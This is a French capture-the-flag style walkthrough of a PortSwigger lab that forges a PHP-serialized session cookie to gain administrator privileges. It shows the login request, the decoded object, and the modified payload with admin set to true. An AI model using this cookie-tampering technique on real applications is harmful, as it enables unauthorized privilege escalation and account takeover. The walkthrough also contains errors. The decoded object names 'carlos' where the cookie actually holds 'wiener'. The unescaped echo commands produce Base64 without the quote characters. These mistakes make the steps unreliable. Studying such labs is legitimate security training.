---
icon: box-open
---

# Modification d’objets sérialisés

### Modifying serialized objects

{% embed url="https://portswigger.net/web-security/deserialization/exploiting/lab-deserialization-modifying-serialized-objects" %}

Ce laboratoire utilise un mécanisme de session basé sur la **sérialisation** et présente une vulnérabilité permettant une **élévation de privilèges**.\
L’objectif est de modifier l’objet sérialisé stocké dans le cookie de session afin d’obtenir des privilèges administrateur, puis de supprimer l’utilisateur **carlos**.

Un compte utilisateur est fourni pour démarrer :

* **Identifiant** : wiener
* **Mot de passe** : peter

**Observation initiale**

Après l’authentification, une requête de connexion est envoyée :

```http
POST /login HTTP/2
Host: 0a66003e03add3bb824ef63c001200c9.web-security-academy.net
Cookie: session=
Content-Length: 30

username=wiener&password=peter
```

Le serveur répond avec un cookie de session :

```http
Set-Cookie: session=Tzo0OiJVc2VyIjoyOntzOjg6InVzZXJuYW1lIjtzOjY6IndpZW5lciI7czo1OiJhZG1pbiI7YjowO30%3d;
```

**Analyse du cookie de session**

Le contenu du cookie est encodé en Base64.\
Une fois décodé, on obtient un objet PHP sérialisé :

```bash
O:4:"User":2:{s:8:"username";s:6:"carlos";s:5:"admin";b:0;}
```

Cet objet contient :

* le nom d’utilisateur (`username`)
* un indicateur de privilèges administrateur (`admin`), défini à `false` (`b:0`)

```http
echo "O:4:"User":2:{s:8:"username";s:6:"carlos";s:5:"admin";b:0;}" | base64 ; echo
```

Réencodage de l’objet en Base64 :

```bash
Tzo0OlVzZXI6Mjp7czo4OnVzZXJuYW1lO3M6NjpjYXJsb3M7czo1OmFkbWluO2I6MDt9Cg==
```

<figure><img src="../../.gitbook/assets/{1EF885D6-E36D-47F6-9A02-F243CDDEBB2B}.png" alt=""><figcaption></figcaption></figure>

**Modification de l’objet sérialisé**

L’objet peut être modifié côté client avant d’être renvoyé au serveur.

1. Changement du nom d’utilisateur en **carlos** :
2. Activation des privilèges administrateur en passant `admin` à `true` :

```bash
echo "O:4:"User":2:{s:8:"username";s:6:"carlos";s:5:"admin";b:1;}" | base64 ; echo
```

3. Réencodage de l’objet en Base64 :

```bash
Tzo0OiJVc2VyIjoyOntzOjg6InVzZXJuYW1lIjtzOjY6ImNhcmxvcyI7czo1OiJhZG1pbiI7YjoxO30lM2Q=
```

**Exploitation**

Le cookie de session est remplacé par la nouvelle valeur modifiée.

<figure><img src="../../.gitbook/assets/{073603FD-94B0-4ABC-9B2D-C2F823E76039}.png" alt=""><figcaption></figcaption></figure>
